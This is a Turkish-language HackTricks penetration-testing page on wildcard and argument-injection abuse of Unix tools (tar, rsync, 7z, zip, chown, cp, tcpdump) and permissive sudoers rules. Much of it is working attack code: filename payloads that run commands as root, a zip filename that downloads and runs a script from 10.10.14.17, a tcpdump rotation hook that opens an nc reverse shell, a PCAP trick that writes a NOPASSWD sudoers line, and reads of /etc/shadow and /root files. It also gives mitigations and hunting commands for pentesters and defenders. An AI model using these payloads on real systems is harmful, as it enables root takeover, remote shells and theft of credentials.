# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Joker Karakterlerin Kötüye Kullanım Püf Noktaları

{{#include ../../banners/hacktricks-training.md}}

> Joker karakter (diğer adıyla *glob*) **argüman enjeksiyonu** , ayrıcalıklı bir betiğin `tar`, `chown`, `rsync`, `zip`, `7z`, … gibi bir Unix ikilisini `*` gibi tırnak içine alınmamış bir joker karakterle çalıştırması durumunda meydana gelir.  
> Kabuk, ikiliyi çalıştırmadan **önce** joker karakteri genişlettiğinden, çalışma dizininde dosya oluşturabilen bir saldırgan, `-` ile başlayan dosya adları oluşturabilir; böylece bunlar **veri yerine seçenekler** olarak yorumlanır ve rastgele bayraklar, hatta komutlar gizlice içeri sokulabilir. etkin bir şekilde keyfi bayrakları, hatta komutları bile gizlice sokabilir.<sup>[[6]](#references)</sup>
> Bu sayfa, 2026'ya kadar olan yararlı temel yöntemleri ve güncel araştırmaları derler.

Ayrıcalıklı görevleri keşfetmek için [cron ve systemd zamanlayıcıları](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md) sayfasına bakın. Arka plan programlarına özgü rsync açıkları için [rsync sızma testi](../../network-services-pentesting/873-pentesting-rsync.md) sayfasına bakın.

## chown / chmod

Joker karakterle genişletilen seçenek gibi görünen bir dosya adı üzerinden `--reference` bayrağını kötüye kullanarak **başvuru dosyasındaki sahip/grup veya izin bitlerini kopyalayabilirsiniz** .<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

root daha sonra şuna benzer bir komut çalıştırdığında:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

Genişletilen `--reference=.drf.php`, açıkça belirtilen sahip/mod değerini geçersiz kılar ve eşleşen dosyaların meta verilerini `.drf.php` dosyasından devralmasına neden olur (yukarıdaki kurulumla dosyalar saldırgan tarafından yazılabilir hâle gelir).<sup>[[6]](#references)</sup>

Yalnızca `chown` satırını değil, ayrıcalıklı yardımcının tamamını inceleyin. Sahipliği değiştirmek, set-user-ID veya set-group-ID bitlerini temizleyebilir; [POSIX, ayrıcalıklı durumun nasıl ele alınacağını uygulamaya bırakır](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Aynı işte daha sonra çalıştırılan bir `chmod`, daha önce seçtiği dosyalarda bu bitleri yeniden ayarlayarak sonucu değiştirebilir. Bunu çalıştırılabilir bir ayrıcalık yükseltme yolu saymadan önce gerçek komut sırasını, yazılabilir glob dizinini, etkilenen dosyayı ve sembolik bağlantı davranışını, ortaya çıkan sahip ve modu ve bağlama noktasının set-user-ID kullanımına izin verip vermediğini doğrulayın. Yardımcı betik okunamıyorsa bu adımlar bilinmiyor demektir.

*PoC ve araç*: [`wildpwn`](https://github.com/localh0t/wildpwn) (birleşik saldırı).<sup>[[7]](#references)</sup>
Ayrıntılar için klasik DefenseCode makalesine de bakın.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>Ayrıcalıklı bir betikte GNU `cp`

Daha düşük ayrıcalıklara sahip bir kullanıcı burada dosya adları oluşturabiliyorsa, çağıranın seçtiği çalışma dizininden düz bir glob kullanarak kopyalama yapan root tarafından çalıştırılan bir betiği (örneğin `cp .version * /etc/app/staged/`) inceleyin. GNU `cp`, `*` genişletmesinden gelen ve tireyle başlayan bir dosya adını seçenek olarak ayrıştırabilir. `--preserve=mode` seçeneği, yeni bir kopyada kaynak dosyanın mod bitlerini koruyabilir; `--target-directory` ise kopyalama hedefini değiştirebilir. Her iki etkinin de doğrulanması için betiğin ilgili dalının, hedefin durumunun, etkin ayrıcalıkların, dosya sistemi politikasının ve GNU `cp` davranışının incelenmesi gerekir; yalnızca sudo kuralının veya betiğin metni, ayrıcalık yükseltildiğini kanıtlamaz. İşlenenlerin başına `./` eklemek veya seçenek ayrıştırmasını `--` ile sonlandırmak, GNU `cp` için bu tireyle başlayan adların seçenek olarak yorumlanmasını önler ([GNU Coreutils SSS](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [`cp` kılavuzu](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

GNU tar'ın **checkpoint** özelliğini ve checkpoint eylemlerini kötüye kullanarak rastgele komutlar çalıştırın.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

root örneğin `tar -czf /root/backup.tgz *` komutunu çalıştırdığında, `shell.sh` root olarak çalıştırılır.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>bsdtar / macOS sıkıştırıcısı geçersiz kılma uyarısı

Yeni macOS sürümlerindeki varsayılan `tar` (`libarchive` tabanlı), GNU tar'ın `--checkpoint` arayüzünü *sunmaz* ; ancak bsdtar, harici bir sıkıştırıcı seçmek için **--use-compress-program** seçeneğini belgelendirir.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Ayrıcalıklı bir betik `tar -cf backup.tar *` çalıştırdığında, kurbanın `PATH` değişkeni üzerinden `sh`'yi seçer ve bsdtar bunu sıkıştırıcı olarak başlatır.<sup>[[11]](#references)</sup> Bu, seçenek enjeksiyonunu kanıtlar ancak tek başına güvenilir bir rastgele komut çalıştırma yöntemi değildir: joker karakterle oluşturulan bir dosya adı `/` içeremez ve bsdtar, saldırganın seçtiği bir kabuk komutu yerine arşiv verisi sağlar. Kod yürütmek için ayrıca `PATH` üzerinden çözümlenen, denetlenebilir bir çalıştırılabilir dosya ya da kullanışlı bir programı belirtebilecek başka bir argüman kanalı gerekir.

---

## rsync

`rsync`, `-e` ve `--rsync-path` gibi komut satırı seçenekleriyle uzak kabuğu veya uzak ikili dosyayı geçersiz kılmanıza olanak tanır.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Kök kullanıcı daha sonra dizini `rsync -az * backup:/srv/` ile arşivlerse, enjekte edilen seçenek uzak kabuk mekanizması üzerinden bir kabuk çalıştırabilir.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (`rsync` modu).

---

## 7-Zip / 7z / 7za

Ayrıcalıklı betik joker karakterin önüne `--` ekleyerek seçenek ayrıştırmayı durdurmak için *önlem alsa* bile, 7-Zip CLI dosya adının başına `@` ekleyerek **dosya listesi dosyalarını** kabul eder. Bunu bir sembolik bağlantıyla birleştirerek *istediğiniz dosyaları dışarı sızdırabilirsiniz*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Kök kullanıcı şuna benzer bir komut çalıştırırsa:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip, `/etc/shadow` hedefine işaret eden `root.txt` dosyasını dosya listesi olarak okumaya çalışır ve hata vererek durur; **içeriği stderr akışına yazdırır**.<sup>[[13]](#references)</sup>

Bu durum `-- *` kullanıldığında da geçerlidir; çünkü 7-Zip CLI, konumsal girdi olarak hem normal dosya adlarını hem de `@listfiles` girdilerini açıkça kabul eder. Bu nedenle `@root.txt` gibi gerçek bir dosya adı yine özel olarak işlenir.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Info-ZIP `zip -T` içinde arşiv adı enjeksiyonu

Ayrı bir güvenlik açığı, ayrıcalıklı bir sarmalayıcı `zip -T` ile saldırganın belirlediği adlı bir arşivi **test ettiğinde** ortaya çıkar; sarmalayıcı bu adı tek bir tırnak içine alınmış argüman olarak geçse ve `*` karakterini hiçbir zaman genişletmese bile. Etkilenen Unix Info-ZIP derlemeleri, arşiv yolunu test aracını çağırmak için kullanılan komuta ekler. Arşivin **dosya adındaki** kabuk meta karakterleri (bir arşiv girdisi veya enjekte edilmiş bir `-TT` seçeneği değil) daha sonra sarmalayıcının kimliğiyle komut çalıştırabilir.<sup>[[19]](#references)[[20]](#references)</sup>

Yüklü paketin yama durumunu kontrol edin: Debian bunu `zip` 3.0-16 sürümünde düzeltti; üretici tarafından geriye taşınan yamalar farklı bir sürüm kullanıyor olabilir. İlk rapora göre macOS `zip` derlemesi etkilenmemiştir.<sup>[[19]](#references)[[21]](#references)</sup>

Etkilenen bir derlemede, silinip atılabilir bir test dizininde bu zararsız deneme, dosya adında kabuk söz dizimi bulunan bir arşiv oluşturur ve ardından `zip -T` ile arşivi test eder. İşaretçi dosya, test aracı komutunun bir kabuk tarafından yorumlandığını gösterir; arşivin geçerli bir arşiv oluşturmanın ötesinde içeriğinin denetlenmesini **gerektirmez** .<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Seçenek gibi görünen üye dosya adları

Bir uygulama, kullanıcı denetimindeki dosya adlarını `zip`'e (`--` olmadan bir joker karakter aracılığıyla ya da adları numaralandırarak) ilettiğinde kullanılabilecek iki pratik temel yöntem daha vardır. Bunlar, arşiv yol adı yerine *üye* olarak iletilen bağımsız değişkenlerin denetlenmesini gerektirir.<sup>[[2]](#references)[[3]](#references)</sup>

- Test kancasıyla RCE: `-T` “arşivi test et” seçeneğini etkinleştirir; `-TT <cmd>` test programını rastgele bir programla değiştirir (uzun biçimi: `--unzip-command <cmd>`). `-` ile başlayan dosya adları enjekte edebiliyorsanız kısa seçenek ayrıştırmasının çalışması için bayrakları farklı dosya adlarına bölün.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Notlar
- `'-T -TT <cmd>'` gibi tek bir dosya adı KULLANMAYIN — kısa seçenekler karakter karakter ayrıştırılır ve bu yöntem başarısız olur. Gösterildiği gibi ayrı belirteçler kullanın.<sup>[[3]](#references)</sup>
- Uygulama dosya adlarındaki eğik çizgileri kaldırıyorsa, yalın bir ana makine/IP adresinden indirin (varsayılan yol `/index.html`) ve `-O` ile yerel olarak kaydedip ardından çalıştırın.<sup>[[3]](#references)</sup>
- Belirteçlerinizin nasıl işlendiğini anlamak için ayrıştırmayı `-sc` (işlenmiş argv'yi göster) veya `-h2` (daha fazla yardım) ile hata ayıklayarak inceleyebilirsiniz.<sup>[[3]](#references)</sup>

Örnek (zip 3.0'da yerel davranış).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Veri sızdırma/ifşa: Web katmanı `zip`'in stdout/stderr çıktısını (basit sarmalayıcılarda sıkça olduğu gibi) yanıt olarak döndürüyorsa, `--help` gibi enjekte edilen seçenekler veya hatalı seçeneklerin neden olduğu hatalar HTTP yanıtında görünür. Bu, komut satırı enjeksiyonunu doğrular ve yükü ayarlamayı kolaylaştırır.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Ek seçenek enjeksiyonu adayları

Ayrıcalıklı bir sarmalayıcı, yazılabilir bir dizini joker karakterle genişlettiğinde, belgelenmiş şu seçenek kancalarını kontrol etmekte fayda var.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| İkili dosya | Kötüye kullanılacak bayrak | Etki |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Bir kabuğa komut dizisi iletme |
| `git`   | `-c core.sshCommand=<cmd>` | Git fetch/push için SSH yerine `<cmd>` kullanma |
| `scp`   | `-S <program>` | SSH uyumlu alternatif bir bağlantı programı kullanma |

Bu temel araçlar, klasik *tar/rsync/zip* örneklerinin ötesinde kontrol edilmeye değer.

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Güvenlik açığı bulunan sarmalayıcıları ve işleri araştırma

Yakın tarihli vaka incelemeleri ve tespit kılavuzları, joker karakter/argv enjeksiyonunun artık yalnızca bir **cron + tar** sorunu olmadığını gösteriyor.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> Aynı hata sınıfı şu alanlarda da görülmeye devam ediyor:

- saldırganın denetimindeki yükleme dizinlerinden "her şeyi zip/tar olarak indir" özelliği sunan web işlevleri
- saldırganın denetimindeki dosya adı/filtre alanlarını içeren bir **tcpdump** sarmalayıcısı sunan tedarikçi/cihaz hata ayıklama kabukları
- yazılabilir dizinlerde `tar`, `rsync`, `7z`, `zip`, `chown` veya `chmod` komutlarını çalıştıran yedekleme ya da döndürme işleri

Yararlı ön inceleme komutları (`pspy` çağrısı, belgelenmiş işlem/dosya olayı ve aralık bayraklarını kullanır).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Hızlı sezgisel kurallar:

- `-- *`, birçok GNU aracı için iyi bir çözümdür; ancak `7z`/`7za` için **geçerli değildir** , çünkü `@listfiles` ayrıca ayrıştırılır.<sup>[[13]](#references)</sup>
- `zip` için, kullanıcı denetimindeki dosya adlarını doğrudan listeleyen sarmalayıcıları arayın; kısa seçeneklerin bölünmesi (`-T` + `-TT <cmd>`) kabuk joker karakteri olmadan da işe yarar.<sup>[[2]](#references)[[3]](#references)</sup>
- `tcpdump` için, **çıktı dosyası adlarını**, **döndürme ayarlarını** veya **yakalama dosyasını yeniden oynatma** bağımsız değişkenlerini denetlemenize izin veren sarmalayıcılara özellikle dikkat edin.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>tcpdump döndürme kancaları (-G/-W/-z): sarmalayıcılardaki argv enjeksiyonu üzerinden RCE

Kısıtlı bir kabuk veya tedarikçi sarmalayıcısı, kullanıcı denetimindeki alanları (ör. bir "dosya adı" parametresi) katı alıntılama/doğrulama olmadan birleştirerek `tcpdump` komut satırını oluşturduğunda, fazladan `tcpdump` bayraklarını araya sıkıştırabilirsiniz. `-G` (zamana dayalı döndürme), `-W` (dosya sayısı sınırı) ve `-z <cmd>` (döndürme sonrası komut) birleşimi, tcpdump'ı çalıştıran kullanıcı olarak (cihazlarda çoğunlukla root) rastgele komut yürütülmesine olanak tanır.<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- `tcpdump`'a iletilen `argv` üzerinde etkide bulunabilirsiniz (ör. `/debug/tcpdump --filter=... --file-name=<HERE>` gibi bir sarmalayıcı aracılığıyla).<sup>[[4]](#references)[[18]](#references)</sup>
- Sarmalayıcı, dosya adı alanındaki boşlukları veya `-` ile başlayan belirteçleri temizlemez.<sup>[[4]](#references)</sup>

Klasik PoC (yazılabilir bir yoldaki ters kabuk betiğini çalıştırır).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` her saniye döndürür ve `-W 1` döndürülen tek dosyadan sonra durur; döndürme gerçekleşmeden önce yakalamanın eşleşen bir paket alması gerekir.<sup>[[18]](#references)</sup>
- `-z <cmd>` döndürme başına döndürme sonrası komutunu bir kez çalıştırır ve kapatılan kayıt dosyasının yolunu bağımsız değişken olarak iletir; betik/yorumlayıcı bağımsız değişkenlerinin işlenişinin yükünüzle uyumlu olduğundan emin olun.<sup>[[18]](#references)</sup>

Çıkarılabilir ortam gerektirmeyen varyantlar:

- Dosya yazmak için başka bir ilkeliniz varsa (ör. çıktının yönlendirilmesine izin veren ayrı bir komut sarmalayıcısı), betiğinizi bilinen bir yola koyun ve `-z /path/script.sh` komutunu tetikleyin; gerekirse betiğin `/bin/sh`'yi çağırmasını sağlayın.<sup>[[18]](#references)</sup>
- Bir üretici sarmalayıcısı döndürülen yolun seçilmesine izin veriyorsa, bu yol denetimini yalnızca kayıt dosyası bağımsız değişkenini yorumlayan bir döndürme sonrası komutla birlikte denetleyin; tek başına yol denetimi dosya içeriğini çalıştırmaz.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: joker karakterler/ek bağımsız değişkenlerle tcpdump → keyfi yazma/okuma ve root erişimi

sudoers'ta kötü örnek:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

Kural, tcpdump'ın belgelenmiş ayrıştırıcısında kullanılabilecek birkaç seçeneği açık bırakır:<sup>[[3]](#references)[[18]](#references)</sup>
- `*` globu ve esnek kalıplar yalnızca ilk `-w` bağımsız değişkenini kısıtlar. `tcpdump` birden fazla `-w` seçeneğini kabul eder; sonuncusu geçerli olur.<sup>[[3]](#references)[[18]](#references)</sup>
- Kural diğer seçenekleri sabitlemez; bu nedenle `-Z`, `-r`, `-V` vb. seçeneklere izin verilir.<sup>[[3]](#references)[[18]](#references)</sup>

İlgili ilkel işlemler aşağıda belgelenmiştir.<sup>[[3]](#references)[[18]](#references)</sup>
- Hedef yolu ikinci bir `-w` ile geçersiz kılın (ilki yalnızca sudoers koşulunu karşılar).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Kısıtlanan dizin ağacından çıkmak için ilk `-w` içinde yol geçişi kullanın.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- `-Z root` ile çıktı sahipliğini zorlayın (her yerde root sahipliğinde dosyalar oluşturur).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- `-r` aracılığıyla hazırlanmış bir yakalamayı yeniden oynatarak PCAP biçimli yazma gerçekleştirin. `-w` çıktısı ikili PCAP başlıkları içerir; bu nedenle **genel amaçlı, baytları tam olarak istediğiniz gibi yazma** yöntemi değildir. sudoers gibi bir metin tüketicisi, başlığı geçersiz sözdizimi olarak reddetse bile sonraki bir yük satırını kabul edebilir; yazmaya güvenmeden önce tüketicinin davranışını doğrulayın.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>İçinde sudoers satırı bulunan bir PCAP'yi yeniden oynatın</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- `-V <file>` ile keyfi dosyaları okuyun/gizli bilgileri sızdırın (bir kayıt dosyaları listesini yorumlar). Hata tanılama çıktıları genellikle satırları yineleyerek içeriği sızdırır.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: Zip argüman enjeksiyonuyla RCE + tcpdump sudo yanlış yapılandırmasıyla ayrıcalık yükseltme](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - Tam Exploit Zinciri](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - Joker Karakter Enjeksiyonu Üzerinden Olası Kabuk Tespiti](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Geleceğe Dönüş: Unix Joker Karakterleri Çığırından Çıkıyor (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [GNU Coreutils `chown` kullanımı](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [GNU Coreutils `chmod` kullanımı](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [GNU tar denetim noktaları](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [bsdtar(1) kılavuzu](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [rsync(1) kılavuzu](https://download.samba.org/pub/rsync/rsync.1)
- [13] [7-Zip komut satırı söz dizimi](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [flock(1) kılavuzu](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [OpenBSD `scp` kılavuzu](https://man.openbsd.org/scp)
- [18] [tcpdump(8) kılavuzu](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Info-ZIP test seçeneği komut enjeksiyonu](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - Info-ZIP test seçeneği komut enjeksiyonu açıklaması](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - Info-ZIP komut enjeksiyonu düzeltmesi](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
